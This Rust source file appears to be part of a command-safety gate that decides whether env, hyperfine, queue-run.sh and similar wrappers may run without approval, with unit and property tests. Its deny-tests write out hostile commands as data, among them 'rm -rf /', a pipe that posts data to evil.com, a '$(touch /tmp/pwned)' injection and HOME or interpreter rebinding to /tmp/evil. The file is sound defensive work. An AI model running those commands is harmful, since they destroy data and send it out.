use crate::parse::{Token, WordSet};
use crate::verdict::{SafetyLevel, Verdict};

pub fn is_safe_env(tokens: &[Token]) -> Verdict {
    let mut cleared = false;
    let mut unset = Vec::new();
    let mut assigned = Verdict::Allowed(SafetyLevel::Inert);
    let mut i = 1;
    while i < tokens.len() && tokens[i].starts_with("-") {
        if tokens[i] == "-i" || tokens[i] == "--ignore-environment" {
            cleared = true;
            i += 1;
        } else if tokens[i] == "-u" || tokens[i] == "--unset" {
            let Some(name) = tokens.get(i + 1) else {
                return Verdict::Denied;
            };
            unset.push(name.as_str().to_string());
            assigned = assigned.combine(crate::envvars::unset_verdict(name.as_str()));
            i += 2;
        } else if let Some(name) = tokens[i].as_str().strip_prefix("--unset=") {
            unset.push(name.to_string());
            assigned = assigned.combine(crate::envvars::unset_verdict(name));
            i += 1;
        } else {
            return Verdict::Denied;
        }
    }
    let mut pairs: Vec<(&str, &str)> = Vec::new();
    let mut config = None;
    let mut expands = false;
    while i < tokens.len() && !tokens[i].starts_with("-") && tokens[i].contains("=") {
        if let Some((name, value)) = tokens[i].as_str().split_once('=') {
            let after = tokens[i + 1..].iter().map(|t| t.as_str());
            if crate::cst::rebinding::resets_a_value(name, value)
                || crate::cst::functions::variable_the_shell_runs(name)
                || crate::envvars::runs_a_shell_with_a_startup_file(name, value, after)
            {
                return Verdict::Denied;
            }
            if !crate::envvars::is_plain_assignment_name(name) {
                return Verdict::Denied;
            }
            pairs.push((name, value));
            expands |= value.contains(['$', '`']) || value.contains(crate::cst::eval::TAGGED_PREFIX);
            if name == crate::pathctx::RIPGREP_CONFIG_PATH {
                config = Some(!value.is_empty());
            }
        }
        i += 1;
    }
    if i >= tokens.len() {
        for (name, value) in pairs {
            assigned = assigned.combine(crate::envvars::prefix_assignment_verdict(name, value, false));
        }
        return if cleared && !expands { assigned } else { Verdict::Denied };
    }
    let _config = crate::pathctx::bind_ripgrep_config(config);
    let _cleared = cleared.then(|| crate::envvars::enter_cleared_env(&pairs));
    if cleared {
        unset.extend(crate::cst::opaque::SESSION_VARS.iter().filter(|name| **name != "PWD").map(ToString::to_string));
    }
    let _unset = crate::cst::enter_unset(unset);
    let _rails_env = crate::pathctx::rails_env::enter_assignments(pairs.iter().copied());
    let inner = shell_words::join(tokens[i..].iter().map(|t| t.as_str()));
    let inner_v = crate::argv_verdict(&inner);
    let reading_git = crate::envvars::is_reading_git_invocation(&tokens[i..], inner_v);
    for (name, value) in pairs {
        assigned = assigned.combine(crate::envvars::prefix_assignment_verdict(name, value, reading_git));
    }
    assigned.combine(inner_v)
}

static HYPERFINE_INERT_VALUE_FLAGS: WordSet = WordSet::new(&[
    "--command-name", "--max-runs", "--min-benchmarking-time", "--min-runs", "--runs", "--sort", "--style", "--time-unit", "--warmup",
    "-M", "-m", "-n", "-r", "-w",
]);

/// Files hyperfine writes. `--output` also takes the words in `HYPERFINE_OUTPUT_WORDS`.
static HYPERFINE_WRITE_FLAGS: WordSet =
    WordSet::new(&["--export-asciidoc", "--export-csv", "--export-json", "--export-markdown", "--output"]);

static HYPERFINE_OUTPUT_WORDS: WordSet = WordSet::new(&["inherit", "null", "pipe"]);

static HYPERFINE_FLAGS_NO_ARG: WordSet =
    WordSet::new(&["--help", "--ignore-failure", "--no-color", "--show-output", "--version", "-N", "-V", "-h", "-i", "-u"]);

/// hyperfine runs this as `<shell> -c <command>`: a keyword, or a shell with options that load no file.
fn is_hyperfine_shell(value: &str) -> bool {
    const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh"];
    const OPTIONS: &[&str] = &["--norc", "--noprofile", "--posix", "-e", "-f", "-u"];
    if value == "none" || value == "default" {
        return true;
    }
    let mut words = value.split(' ').filter(|w| !w.is_empty());
    words
        .next()
        .is_some_and(|program| trusted_inner_command(program) && SHELLS.contains(&program.rsplit('/').next().unwrap_or(program)))
        && words.all(|w| OPTIONS.contains(&w))
}

/// The verdict for the value of one hyperfine flag, or `None` for a flag that is not listed.
fn hyperfine_value_verdict(flag: &str, value: &str) -> Option<Verdict> {
    let inert = Verdict::Allowed(SafetyLevel::Inert);
    if HYPERFINE_INERT_VALUE_FLAGS.iter().any(|f| f == flag) {
        Some(inert)
    } else if HYPERFINE_WRITE_FLAGS.iter().any(|f| f == flag) {
        let stream = value == "-" || (flag == "--output" && HYPERFINE_OUTPUT_WORDS.iter().any(|w| w == value));
        Some(if stream { inert } else { crate::engine::resolve::write_target_verdict(value) })
    } else if flag == "--shell" || flag == "-S" {
        Some(if is_hyperfine_shell(value) { inert } else { Verdict::Denied })
    } else {
        None
    }
}

pub fn is_safe_hyperfine(tokens: &[Token]) -> Verdict {
    let mut combined = Verdict::Allowed(SafetyLevel::Inert);
    let mut options = true;
    let mut i = 1;
    while i < tokens.len() {
        let t = &tokens[i];
        i += 1;
        let v = if !options || !t.starts_with("-") {
            crate::command_verdict(t.as_str())
        } else if *t == "--" {
            options = false;
            continue;
        } else if let Some((flag, value)) = t.as_str().split_once('=') {
            match hyperfine_value_verdict(flag, value) {
                Some(v) => v,
                None if HYPERFINE_FLAGS_NO_ARG.iter().any(|f| f == flag) => Verdict::Allowed(SafetyLevel::Inert),
                None => Verdict::Denied,
            }
        } else if HYPERFINE_FLAGS_NO_ARG.contains(t) {
            continue;
        } else if *t == "-S" {
            // `-S SHELL` in hyperfine 1 and a bare switch in hyperfine 2, so a word that is not a
            // known shell is judged by the next turn as a command to run.
            i += usize::from(tokens.get(i).is_some_and(|next| is_hyperfine_shell(next.as_str())));
            continue;
        } else {
            let value = tokens.get(i).map_or("", |v| v.as_str());
            i += 1;
            hyperfine_value_verdict(t.as_str(), value).unwrap_or(Verdict::Denied)
        };
        if !v.is_allowed() {
            return Verdict::Denied;
        }
        combined = combined.combine(v);
    }
    combined
}

fn is_plain_cmd_name(s: &str) -> bool {
    !s.is_empty()
        && s != "."
        && s != ".."
        && !s.starts_with('-')
        && !crate::cst::check::is_opaque_value(s)
        && !s.contains("__SAFE_CHAINS_")
        && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '+'))
}

fn trusted_inner_command(arg0: &str) -> bool {
    const STD_BINS: &[&str] = &["/usr/bin/", "/bin/", "/usr/local/bin/", "/opt/homebrew/bin/", "/opt/bin/", "/sbin/", "/usr/sbin/"];
    if !arg0.contains('/') {
        return is_plain_cmd_name(arg0);
    }
    STD_BINS.iter().find_map(|p| arg0.strip_prefix(p)).is_some_and(is_plain_cmd_name)
}

fn strip_env_home(s: &str) -> Option<&str> {
    let home = crate::process_home::var().ok()?;
    let home = home.trim_end_matches('/');
    if home.is_empty() || !home.starts_with('/') {
        return None;
    }
    if let Some(rel) = s.strip_prefix(home).and_then(|r| r.strip_prefix('/')) {
        return Some(rel);
    }
    let canon = std::fs::canonicalize(home).ok()?;
    let canon = canon.to_str()?.trim_end_matches('/');
    (!canon.is_empty() && canon.starts_with('/')).then(|| s.strip_prefix(canon)?.strip_prefix('/'))?
}

const HOME_QUEUE_RUN_INSTALLS: &[&str] = &["bin/queue-run.sh", "tools/lib/queue-run.sh"];

fn valid_home_rel_queue_run(rel: &str) -> bool {
    HOME_QUEUE_RUN_INSTALLS.contains(&rel)
}

fn trusted_queue_run_path(arg0: &str) -> bool {
    if !matches!(crate::pathctx::binding("HOME"), crate::pathctx::Binding::Unbound) {
        return false;
    }
    if trusted_inner_command(arg0) {
        if !arg0.contains('/') {
            return true;
        }
        let resolved = crate::pathctx::place(arg0, None).into_judged();
        return trusted_inner_command(&resolved)
            || resolved
                .strip_prefix("~/")
                .or_else(|| strip_env_home(&resolved))
                .is_some_and(valid_home_rel_queue_run);
    }
    let raw_rel = arg0
        .strip_prefix("~/")
        .or_else(|| arg0.strip_prefix("$HOME/"))
        .or_else(|| arg0.strip_prefix("${HOME}/"))
        .or_else(|| strip_env_home(arg0));
    let Some(rel) = raw_rel.filter(|r| valid_home_rel_queue_run(r)) else {
        return false;
    };
    let tilde = format!("~/{rel}");
    let resolved = crate::pathctx::place(&tilde, None).into_judged();
    resolved
        .strip_prefix("~/")
        .or_else(|| strip_env_home(&resolved))
        .is_some_and(valid_home_rel_queue_run)
}

fn valid_queue_run_label(val: &str) -> bool {
    !val.is_empty()
        && val != "--"
        && !crate::cst::check::is_opaque_value(val)
        && !val.contains("__SAFE_CHAINS_")
        && !val.contains(['\n', '\r', '\0'])
}

fn valid_queue_run_wait(val: &str) -> bool {
    !val.is_empty()
        && !crate::cst::check::is_opaque_value(val)
        && !val.contains("__SAFE_CHAINS_")
        && val.bytes().all(|b| b.is_ascii_digit())
}

pub fn is_safe_queue_run(tokens: &[Token]) -> Verdict {
    let Some(arg0) = tokens.first() else {
        return Verdict::Denied;
    };
    if !trusted_queue_run_path(arg0.as_str()) {
        return Verdict::Denied;
    }
    if tokens.get(1).map(Token::as_str) != Some("run") {
        return Verdict::Denied;
    }
    let mut i = 2;
    let mut saw_sep = false;
    while i < tokens.len() {
        let t = tokens[i].as_str();
        if t == "--" {
            i += 1;
            saw_sep = true;
            break;
        }
        if t == "--label" {
            let Some(val) = tokens.get(i + 1) else {
                return Verdict::Denied;
            };
            if !valid_queue_run_label(val.as_str()) {
                return Verdict::Denied;
            }
            i += 2;
            continue;
        }
        if t == "--wait" {
            let Some(val) = tokens.get(i + 1) else {
                return Verdict::Denied;
            };
            if !valid_queue_run_wait(val.as_str()) {
                return Verdict::Denied;
            }
            i += 2;
            continue;
        }
        if t.strip_prefix("--label=").is_some_and(valid_queue_run_label) || t.strip_prefix("--wait=").is_some_and(valid_queue_run_wait) {
            i += 1;
            continue;
        }
        return Verdict::Denied;
    }
    if !saw_sep || i >= tokens.len() || !trusted_inner_command(tokens[i].as_str()) {
        return Verdict::Denied;
    }
    let inner = shell_words::join(tokens[i..].iter().map(Token::as_str));
    crate::argv_verdict(&inner)
}

fn is_safe_command_builtin(tokens: &[Token]) -> Verdict {
    let mut i = 1;
    let mut lookup = false;
    let mut help = false;
    while i < tokens.len() {
        match tokens[i].as_str() {
            "-p" => i += 1,
            "-v" | "-V" => {
                lookup = true;
                i += 1;
            }
            "--help" | "-h" | "--version" => {
                help = true;
                i += 1;
            }
            _ => break,
        }
    }
    if lookup {
        return Verdict::Allowed(SafetyLevel::Inert);
    }
    if i >= tokens.len() {
        return if help { Verdict::Allowed(SafetyLevel::Inert) } else { Verdict::Denied };
    }
    let inner = shell_words::join(tokens[i..].iter().map(Token::as_str));
    crate::command_verdict(&inner)
}

pub(crate) fn dispatch(cmd: &str, tokens: &[Token]) -> Option<Verdict> {
    match cmd {
        "command" => Some(is_safe_command_builtin(tokens)),
        "env" => Some(is_safe_env(tokens)),
        "queue-run.sh" => Some(is_safe_queue_run(tokens)),
        "hyperfine" => Some(is_safe_hyperfine(tokens)),
        _ => None,
    }
}

pub fn command_docs() -> Vec<crate::docs::CommandDoc> {
    use crate::docs::CommandDoc;
    vec![
        CommandDoc::handler(
            "env",
            "https://www.gnu.org/software/coreutils/manual/coreutils.html#env-invocation",
            "Strips flags (-i, --ignore-environment, -u, --unset) and KEY=VALUE pairs, then recursively validates the inner command; bare env -i KEY=VALUE prints only the given pairs.",
            "wrappers",
        ),
        CommandDoc::handler(
            "hyperfine",
            "https://github.com/sharkdp/hyperfine#readme",
            "Recursively validates each benchmarked command.",
            "wrappers",
        ),
    ]
}

#[cfg(test)]
mod tests {
    use proptest::prelude::*;

    use crate::is_safe_command;
    use crate::parse::Token;
    use crate::verdict::{SafetyLevel, Verdict};

    fn check(cmd: &str) -> bool {
        is_safe_command(cmd)
    }

    safe! {
        timeout_bundle_exec: "timeout 120 bundle exec rspec",
        timeout_git_log: "timeout 30 git log --oneline",
        timeout_signal_flag: "timeout -s KILL 60 bundle exec rspec",
        timeout_preserve_status: "timeout --preserve-status 120 git status",
        time_bundle_exec: "time bundle exec rspec",
        time_git_log: "time git log --oneline -5",
        // engine-authoritative: `time rm file` deletes a WORKTREE file → developer.
        time_worktree_rm: "time rm file",
        env_safe_command: "env ls -la",
        env_make_dry_run: "env make -n",
        env_make_jobs_dry_run: "env make -j -n",
        env_with_var: "env FOO=bar ls -la",
        env_multiple_vars: "env FOO=bar BAZ=qux git status",
        env_unset_flag: "env -u FOO git log",
        env_cleared_vars_only: "env -i FOO=bar",
        env_ignore_flag_with_restated_path: "env -i PATH=/usr/bin ls",
        nice_safe_command: "nice git log",
        nice_with_priority: "nice -n 10 cargo test",
        ionice_safe_command: "ionice git log",
        hyperfine_safe_command: "hyperfine 'ls -la'",
        hyperfine_with_warmup: "hyperfine --warmup 3 'git status'",
        hyperfine_multiple_safe_commands: "hyperfine 'fd . src' 'find src'",
        timeout_nested_bash_safe: "timeout 120 bash -c 'git log | head -5'",
        env_nested_bash_safe: "env FOO=bar bash -c 'git status'",
        dotenv_separator: "dotenv -- git status",
        dotenv_env_flag: "dotenv -e .env.local git log",
    }

    denied! {
        env_ignore_flag_drops_protective_vars: "env -i mise ls",
        dotenv_bundle_exec_rspec_denied: "dotenv bundle exec rspec spec/foo_spec.rb",
        dotenv_with_file_rspec_denied: "dotenv -f .env.test bundle exec rspec",
        dotenv_with_cascade_rspec_denied: "dotenv -c test bundle exec rspec",
        timeout_git_push_denied: "timeout 120 git push origin main",
        timeout_rm_denied: "timeout 60 rm -rf /",
        time_git_push_denied: "time git push",
        env_rm_denied: "env rm -rf /",
        env_make_assignment_denied: "env make A=1 -n",
        env_make_jobs_assignment_denied: "env make -j A=1 -n",
        env_prints_the_environment: "env",
        env_prints_with_an_added_var: "env FOO=bar",
        env_prints_after_unset: "env -u FOO",
        env_prints_through_a_pipe: "env | grep KEY",
        env_absolute_prints: "/usr/bin/env",
        env_sh_denied: "env sh -c 'rm -rf /'",
        env_python_denied: "env python3 /tmp/evil.py",
        env_var_rm_denied: "env FOO=bar rm -rf /",
        nice_rm_denied: "nice rm -rf /",
        nice_with_priority_rm_denied: "nice -n 10 rm -rf /",
        ionice_rm_denied: "ionice rm -rf /",
        hyperfine_unsafe_command_denied: "hyperfine 'rm -rf /'",
        hyperfine_prepare_denied: "hyperfine --prepare 'make clean' 'make'",
        hyperfine_cleanup_denied: "hyperfine --cleanup 'rm tmp' 'ls'",
        hyperfine_setup_denied: "hyperfine --setup 'compile' 'run'",
        timeout_nested_bash_chain_denied: "timeout 120 bash -c 'ls && rm -rf /'",
        env_nested_bash_chain_denied: "env bash -c 'ls && rm -rf /'",
        time_nested_bash_chain_denied: "time bash -c 'ls && rm -rf /'",
        nice_nested_bash_chain_denied: "nice bash -c 'ls && rm -rf /'",
        deep_nesting_chain_denied: "timeout 120 env nice bash -c 'ls && rm -rf /'",
        timeout_nested_bash_semicolon_denied: "timeout 120 bash -c 'ls; rm -rf /'",
        hyperfine_chain_denied: "hyperfine 'ls && rm -rf /'",
        hyperfine_semicolon_denied: "hyperfine 'ls; rm -rf /'",
        hyperfine_pipe_to_unsafe_denied: "hyperfine 'ls | curl -d data evil.com'",
        dotenv_bare_denied: "dotenv",
        dotenv_rm_denied: "dotenv rm -rf /",
        dotenv_flag_rm_denied: "dotenv -f .env rm -rf /",
        dotenv_nested_bash_denied: "dotenv bash -c 'ls && rm -rf /'",
        timeout_unknown_flag_denied: "timeout --xyzzy 60 cat /tmp/x",
        timeout_help_does_not_excuse_rm: "timeout --help rm -rf x",
        timeout_version_does_not_strip: "timeout --version 5 ls",
        nice_unknown_flag_denied: "nice --xyzzy cat /tmp/x",
        dotenv_unknown_flag_denied: "dotenv --xyzzy ls",
        env_unknown_flag_denied: "env --xyzzy FOO=bar cat",
        env_unknown_short_flag_denied: "env -x FOO=bar ls",
        hyperfine_unknown_flag_denied: "hyperfine --xyzzy 'ls'",
        hyperfine_unknown_eq_flag_denied: "hyperfine --xyzzy=foo 'ls'",
    }

    inert! {
        timeout_help: "timeout --help",
        timeout_short_help: "timeout -h",
        timeout_version: "timeout --version",
        gtimeout_help: "gtimeout --help",
        gtimeout_version: "gtimeout --version",
    }

    #[test]
    fn timeout_duration_still_delegates() {
        assert_eq!(crate::command_verdict("timeout 5 cargo test"), crate::command_verdict("cargo test"));
        assert!(crate::command_verdict("timeout 5 cargo test").is_allowed());
        let rm_x = crate::command_verdict("rm -rf x");
        assert_eq!(crate::command_verdict("timeout 5 rm -rf x"), rm_x);
        assert_eq!(rm_x, Verdict::Allowed(SafetyLevel::SafeWrite));
        assert_eq!(crate::command_verdict("timeout 5 rm -rf /"), Verdict::Denied);
        assert_eq!(crate::command_verdict("rm -rf /"), Verdict::Denied);
    }

    #[test]
    fn timeout_help_explain_says_auto_approves() {
        let explanation = crate::cst::explain("timeout --help");
        let text = explanation.render_for_person();
        assert!(explanation.overall.is_allowed(), "{text}");
        assert!(text.contains("safe-chains: auto-approves."), "{text}");
        assert!(text.contains("timeout --help"), "{text}");
    }

    fn tilde(rel: &str) -> String {
        format!("~{rel}")
    }

    #[test]
    fn queue_run_wrapper_cases() {
        let mut paths = vec![
            "queue-run.sh".to_string(),
            tilde("/bin/queue-run.sh"),
            "$HOME/bin/queue-run.sh".to_string(),
            "${HOME}/bin/queue-run.sh".to_string(),
            "/opt/bin/queue-run.sh".to_string(),
            tilde("/tools/lib/queue-run.sh"),
            "$HOME/tools/lib/queue-run.sh".to_string(),
        ];
        if let Ok(home) = crate::process_home::var()
            && home.starts_with('/')
        {
            paths.push(format!("{}/bin/queue-run.sh", home.trim_end_matches('/')));
            paths.push(format!("{}/tools/lib/queue-run.sh", home.trim_end_matches('/')));
        }
        for p in &paths {
            assert_eq!(
                crate::command_verdict(&format!("RUST_TEST_THREADS=4 {p} run --label sc -- cargo test --jobs 4")),
                Verdict::Allowed(SafetyLevel::SafeRead),
            );
            assert_eq!(crate::command_verdict(&format!("{p} run --label sc -- cargo fmt")), Verdict::Allowed(SafetyLevel::SafeWrite));
            assert_eq!(
                crate::command_verdict(&format!("{p} run --label=sc -- cargo clippy --all-targets -- -D warnings")),
                Verdict::Allowed(SafetyLevel::SafeRead),
            );
            assert_eq!(
                crate::command_verdict(&format!("{p} run --wait 60 --label sc -- git status")),
                Verdict::Allowed(SafetyLevel::Inert)
            );
            assert_eq!(crate::command_verdict(&format!("{p} run --wait=60 -- ls -la")), Verdict::Allowed(SafetyLevel::Inert));
            assert_eq!(crate::command_verdict(&format!("{p} run -- cat Cargo.toml")), Verdict::Allowed(SafetyLevel::SafeRead));
            assert_eq!(crate::command_verdict(&format!("{p} run -- /usr/bin/git status")), Verdict::Allowed(SafetyLevel::Inert));
            for denied_cmd in [
                format!("{p} run --label sc -- rm -rf /"),
                format!("{p} run --label sc -- git push origin main"),
                format!("{p} run -- '/x$(touch /tmp/pwned)/ls'"),
                format!("{p} run -- 'ls; rm -rf /'"),
                format!("{p} run -- ./ls"),
                format!("{p} run -- /tmp/ls"),
                format!("{p} run -- $(pwd)"),
                format!("{p} run -- __SAFE_CHAINS_UNKNOWN__"),
                p.clone(),
                format!("{p} status"),
                format!("{p} gc"),
                format!("{p} status -- cargo test"),
                format!("{p} run"),
                format!("{p} run --"),
                format!("{p} run --label sc"),
                format!("{p} run --label sc --"),
                format!("{p} run --label -- cargo test"),
                format!("{p} run --label -- -- cargo test"),
                format!("{p} run --label= -- cargo test"),
                format!("{p} run --label $(pwd) -- cargo test"),
                format!("{p} run --wait= -- cargo test"),
                format!("{p} run --wait soon -- cargo test"),
                format!("{p} run --wait=soon -- cargo test"),
                format!("{p} run --wait -1 -- cargo test"),
                format!("{p} run --wait $(echo 5) -- cargo test"),
                format!("{p} run cargo test"),
                format!("{p} run --label sc cargo test"),
                format!("{p} run --unknown -- cargo test"),
                format!("{p} run --label sc --extra -- cargo test"),
                format!("{p} run extra --label sc -- cargo test"),
            ] {
                assert_eq!(crate::command_verdict(&denied_cmd), Verdict::Denied, "{denied_cmd}");
            }
        }
        for untrusted_path in [
            "./queue-run.sh".to_string(),
            "../queue-run.sh".to_string(),
            "scripts/queue-run.sh".to_string(),
            "/tmp/queue-run.sh".to_string(),
            "/var/tmp/queue-run.sh".to_string(),
            tilde("/queue-run.sh"),
            tilde("/projects/repo/queue-run.sh"),
            tilde("/Downloads/queue-run.sh"),
            tilde("/bin/../tmp/queue-run.sh"),
            tilde("/$(pwd)/queue-run.sh"),
            tilde("/.worktrees/evil/queue-run.sh"),
            tilde("/Library/Caches/evil/queue-run.sh"),
            tilde("/code/evil/queue-run.sh"),
            tilde("/bin/evil/queue-run.sh"),
            tilde("/tools/queue-run.sh"),
            tilde("/tools/evil/queue-run.sh"),
            tilde("/tools/lib/evil/queue-run.sh"),
            "$HOME/.worktrees/evil/queue-run.sh".to_string(),
            "/opt/bin/evil/queue-run.sh".to_string(),
        ] {
            let cmd = format!("{untrusted_path} run -- git status");
            assert_eq!(crate::command_verdict(&cmd), Verdict::Denied, "{cmd}");
        }
        assert_eq!(crate::command_verdict("HOME=/tmp; $HOME/bin/queue-run.sh run -- git status"), Verdict::Denied);
        assert_eq!(crate::command_verdict("HOME=./evil; $HOME/bin/queue-run.sh run -- git status"), Verdict::Denied);
        assert_eq!(crate::command_verdict("QUEUE_RUN_PERL=/tmp/evil queue-run.sh run -- ls"), Verdict::Denied);
        assert_eq!(crate::command_verdict("QUEUE_RUN_DIR=/etc queue-run.sh run -- ls"), Verdict::Denied);
        assert_eq!(crate::command_verdict("QUEUE_RUN_DIR=./slots queue-run.sh run -- ls"), Verdict::Allowed(SafetyLevel::SafeWrite));
        assert_eq!(crate::command_verdict("QUEUE_RUN_HELD=/tmp/slot-0 queue-run.sh run -- ls"), Verdict::Denied);
        assert_eq!(crate::command_verdict("QUEUE_RUN_FD=9 queue-run.sh run -- ls"), Verdict::Denied);
        assert_eq!(crate::command_verdict("QUEUE_RUN_FD_BASE=9 queue-run.sh run -- ls"), Verdict::Denied);
    }

    fn arb_queue_run_flag() -> impl Strategy<Value = String> {
        prop_oneof![
            "[a-zA-Z0-9._-]{1,10}".prop_filter("not --", |l| l != "--").prop_map(|l| format!("--label {l}")),
            "[a-zA-Z0-9._-]{1,10}".prop_filter("not --", |l| l != "--").prop_map(|l| format!("--label={l}")),
            "[0-9]{1,4}".prop_map(|w| format!("--wait {w}")),
            "[0-9]{1,4}".prop_map(|w| format!("--wait={w}")),
        ]
    }

    proptest! {
        #![proptest_config(ProptestConfig::with_cases(500))]

        /// INVARIANT: a `queue-run.sh` under the home folder is trusted at its installed
        /// locations only. Any other folder under `~`, however plain its segments, is refused.
        #[test]
        fn a_queue_run_under_home_is_trusted_only_where_it_is_installed(
            segments in prop::collection::vec("[a-zA-Z0-9._-]{1,8}", 1..4),
        ) {
            let rel = segments.join("/");
            let installed = rel == "bin" || rel == "tools/lib";
            for spelled in [format!("~/{rel}/queue-run.sh"), format!("$HOME/{rel}/queue-run.sh")] {
                let verdict = crate::command_verdict(&format!("{spelled} run -- git status"));
                if installed {
                    prop_assert_eq!(verdict, Verdict::Allowed(SafetyLevel::Inert), "{}", spelled);
                } else {
                    prop_assert_eq!(verdict, Verdict::Denied, "{}", spelled);
                }
            }
        }

        /// INVARIANT (dispatch-table closure). `dispatch` only forwards to the wrapper
        /// handlers it is wired to (`env`, `queue-run.sh`, and `hyperfine`). For every OTHER
        /// command name — any ASCII string the gate might be asked about — it returns `None`,
        /// leaving the verdict to the engine / registry. A regression that added or removed a
        /// wired name without updating both the dispatch arm and the handlers that match it
        /// would flip this.
        #[test]
        fn dispatch_unknown_command_returns_none(
            name in "[a-zA-Z][a-zA-Z0-9_-]{0,12}",
            tail in proptest::collection::vec(any::<String>(), 0..4),
        ) {
            prop_assume!(name != "env" && name != "hyperfine" && name != "queue-run.sh");
            let tokens: Vec<Token> = std::iter::once(Token::from_test(&name))
                .chain(tail.into_iter().map(|s| Token::from_test(&s)))
                .collect();
            prop_assert!(
                super::dispatch(&name, &tokens).is_none(),
                "dispatch({:?}, …) leaked Some(_) for an unwired command", name
            );
        }

        /// INVARIANT (dispatch forwarding for `env`). The `env` arm of `dispatch` is a thin
        /// pass-through to `is_safe_env`. For ANY token list the two must agree, including the
        /// case where the wrapper accepts and the case where it denies. A regression that
        /// replaced the call with a different function (or applied a transform on the way in)
        /// would break the equality in exactly one direction.
        #[test]
        fn dispatch_env_matches_is_safe_env(
            tail in proptest::collection::vec(any::<String>(), 0..6),
        ) {
            let tokens: Vec<Token> = std::iter::once(Token::from_test("env"))
                .chain(tail.into_iter().map(|s| Token::from_test(&s)))
                .collect();
            prop_assert_eq!(
                super::dispatch("env", &tokens),
                Some(super::is_safe_env(&tokens)),
                "dispatch(\"env\", …) drifted from is_safe_env"
            );
        }

        /// INVARIANT (dispatch forwarding for `hyperfine`). Same closure as the `env` case but
        /// for the second wired command — pinning both arms of the match independently so a
        /// regression that touched only one is caught here.
        #[test]
        fn dispatch_hyperfine_matches_is_safe_hyperfine(
            tail in proptest::collection::vec(any::<String>(), 0..6),
        ) {
            let tokens: Vec<Token> = std::iter::once(Token::from_test("hyperfine"))
                .chain(tail.into_iter().map(|s| Token::from_test(&s)))
                .collect();
            prop_assert_eq!(
                super::dispatch("hyperfine", &tokens),
                Some(super::is_safe_hyperfine(&tokens)),
                "dispatch(\"hyperfine\", …) drifted from is_safe_hyperfine"
            );
        }

        #[test]
        fn dispatch_queue_run_matches_is_safe_queue_run(
            tail in proptest::collection::vec(any::<String>(), 0..6),
        ) {
            let tokens: Vec<Token> = std::iter::once(Token::from_test("queue-run.sh"))
                .chain(tail.into_iter().map(|s| Token::from_test(&s)))
                .collect();
            prop_assert_eq!(
                super::dispatch( "queue-run.sh", &tokens),
                Some(super::is_safe_queue_run(&tokens)),
                "dispatch(\"queue-run.sh\", …) drifted from is_safe_queue_run"
            );
        }

        /// ORACLE (assignment-loop = fold over `assignment_verdict`). The `env` handler, when
        /// fed only recognized flags followed by `KEY=VALUE` pairs and NO command, must
        /// produce exactly the reduce-combine (starting from `Allowed(Inert)`) of
        /// `assignment_verdict` for each pair. The names are drawn from the unlisted prefix
        /// `XX…` so `assignment_verdict` itself collapses to `Allowed(Inert)` for every pair
        /// and the property pins the loop's start value, its combine operator, and the fact
        /// that the function does not over-merge the trailing `Allowed(Inert)` (e.g. by also
        /// classifying the empty tail). A regression that swallowed a token, started from
        /// `Denied`, or used `.min` instead of `.max` for the level would break this.
        #[test]
        fn is_safe_env_assignment_loop_combines_assignment_verdict(
            pairs in proptest::collection::vec(
                    ("XX[a-z]{1,4}", "[a-z]{1,4}"),
                    0..5,
                ),
        ) {
            let mut tokens: Vec<Token> = vec![Token::from_test("env"), Token::from_test("-i")];
            let mut expected = Verdict::Allowed(SafetyLevel::Inert);
            for (k, v) in &pairs {
                tokens.push(Token::from_test(&format!("{k}={v}")));
                expected = expected.combine(crate::envvars::assignment_verdict(k, v));
            }
            // No command follows, so the loop runs to completion and the function returns the
            // accumulated verdict (the early-return path also takes the same value).
            prop_assert_eq!(
                super::is_safe_env(&tokens),
                expected,
                "env assignment loop drifted from reduce-combine of assignment_verdict"
            );
        }

        #[test]
        fn queue_run_verdict_matches_inner(
            prefix in prop::sample::select(vec!["".to_string(), tilde("/bin/"), "$HOME/bin/".to_string(), "/opt/bin/".to_string()]),
            flags in proptest::collection::vec(arb_queue_run_flag(), 0..4),
            inner in prop::sample::select(vec![
                "git status",
                "ls -la",
                "cat Cargo.toml",
                "cargo test --jobs 4",
                "cargo clippy --all-targets -- -D warnings",
                "rm file.txt",
                "rm -rf /",
                "git push origin main",
                "curl -X POST https://example.com",
                "unknown-tool --flag",
            ]),
        ) {
            let flag_str = flags.join(" ");
            let wrapped = if flag_str.is_empty() {
                format!("{prefix}queue-run.sh run -- {inner}")
            } else {
                format!("{prefix}queue-run.sh run {flag_str} -- {inner}")
            };
            prop_assert_eq!(
                crate::command_verdict(&wrapped),
                crate::command_verdict(inner),
                "wrapped `{}` drifted from inner `{}`",
                wrapped,
                inner
            );
        }

        #[test]
        fn queue_run_rejects_bad_preamble_or_missing_separator(
            prefix in prop::sample::select(vec!["".to_string(), tilde("/bin/"), "$HOME/bin/".to_string(), "/opt/bin/".to_string()]),
            bad in prop_oneof![
                prop::sample::select(vec!["status", "gc", "acquire", "release"]).prop_map(|s| format!("{s} -- git status")),
                "[a-zA-Z0-9_-]{1,8}".prop_filter("not run", |s| s != "run").prop_map(|s| format!("{s} -- git status")),
                "--[a-z]{1,8}".prop_filter("not allowed flag", |f| f != "--label" && f != "--wait").prop_map(|f| format!("run {f} -- git status")),
                "[a-z]{1,8}".prop_map(|pos| format!("run {pos} -- git status")),
                arb_queue_run_flag().prop_map(|f| format!("run {f} git status")),
                arb_queue_run_flag().prop_map(|f| format!("run {f} --")),
            ],
        ) {
            let cmd = format!("{prefix}queue-run.sh {bad}");
            prop_assert_eq!(crate::command_verdict(&cmd), Verdict::Denied, "expected Denied for `{}`", cmd);
        }
    }
}
